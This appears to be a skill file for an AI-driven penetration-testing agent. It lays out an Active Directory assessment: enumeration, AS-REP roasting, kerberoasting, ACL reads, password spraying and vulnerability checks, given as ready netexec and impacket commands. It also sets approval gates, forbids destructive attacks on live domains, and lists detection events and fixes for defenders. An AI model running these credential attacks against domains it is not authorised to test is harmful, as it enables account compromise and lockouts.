---
name: active-directory
description: "Active Directory and Windows domain testing. Use when a scope has a domain controller, LDAP, Kerberos or SMB, or you hold a domain user: BloodHound, roasting, delegation, ACL rights, password spray."
metadata:
  user-invocable: "true"
  credit: "written for osm"
---

# Active Directory

In a domain most ways up are rights somebody gave away. Read first, one account per proof, change nothing without the user's OK.
Put the domain, the DC's full name and its address in the scope. U, P = your account, DC = the domain controller.

1. What is it? nxc smb DC   and   nxc ldap DC (domain, signing). Then an empty login: nxc smb DC -u '' -p '' --shares --users
   A [+] alone is nothing: it counts only if shares or users are listed.
2. Password rules, before any guess: nxc smb DC -u U -p P --pass-pol   and   nxc ldap DC -u U -p P --pso (stricter rules for
   some groups; a normal user often can't see them, so an empty answer is no promise).
3. Read: nxc ldap DC -u U -p P --users   (descriptions often hold passwords), then --admin-count, --find-delegation, --gmsa.
   nxc smb DC -u U -p P -M gpp_password   and   --shares. Map, as a background job:
   bloodhound-ce-python -u U -p P -d DOMAIN -ns DC --dns-tcp -c DCOnly --zip   (asks only the DC).
4. Accounts without pre-authentication: nxc ldap DC -u U -p P --asreproast asrep.txt
5. Service accounts: list, no tickets yet: GetUserSPNs.py DOMAIN/U:P -dc-ip DC   Then ONE with an old password and rights:
   nxc ldap DC -u U -p P --kerberoasting tgs.txt --kerberoast-account NAME   Crack offline: password-cracking.
6. Rights on objects (BloodHound may be out of date, so read them live):
   dacledit.py -action read -principal U -target VICTIM DOMAIN/U:P -dc-ip DC
7. Known bugs, as a check only: nxc smb DC -u U -p P -M nopac ; the same with -M enum_cve (compares build numbers, no proof).
8. Certificate services there (nxc ldap DC -u U -p P -M adcs)? ad-certificates. A login for other hosts? lateral-movement.

Answers
- (Pwn3d!) = admin on that host. STATUS_PASSWORD_MUST_CHANGE or _EXPIRED = the password was right.
- KDC_ERR_PREAUTH_FAILED = wrong password, and it counts. KDC_ERR_ETYPE_NOSUPP = RC4 is off, normal today: use the AES key.
- KRB_AP_ERR_SKEW = your clock differs by more than 5 minutes: the user must set it.

Ask first
- Spray: one password, one round per lockout window, skip users whose BadPW in --users is above 0:
  nxc smb DC -u users.txt -p PASSWORD --continue-on-success
  --no-bruteforce and --jitter do NOT prevent lockouts.
- -M zerologon only tries the login, but up to 2000 times. Any write: group, ACL, SPN (--targeted-kerberoast), new computer.

Never on a live domain
- A Zerologon exploit: it empties the DC's password and breaks the domain. -M resetnightmare: it resets a real password.
- --ntds or a full DCSync, the krbtgt account, golden tickets. After STATUS_ACCOUNT_LOCKED_OUT: stop, tell the user.

Outside osm: poisoning (LLMNR, mitm6), coercion with relay, timeroast. They need broadcast, UDP or a listener the target can reach.
From here show only that relay is possible: nxc smb HOSTS --gen-relay-list out.txt (signing not required).

Proof: one cracked test or service account and one login with it, password masked. For a right: the ACL entry itself. DCSync: the two
replication rights on the domain object, no dump.

Do not report: users readable by a domain user, a service account with an SPN alone, machine account quota 10 alone, delegation on a DC.

Seen by defenders / fix
- Spray 4625, 4771, 4740: banned-password list. AS-REP 4768 with pre-auth type 0: turn pre-auth on. Kerberoast 4769, RC4 (0x17), many
  services: gMSA, AES only. DCSync 4662 from a non-DC, ACL changes 5136: take the right away. Zerologon 5827 to 5831: patch.
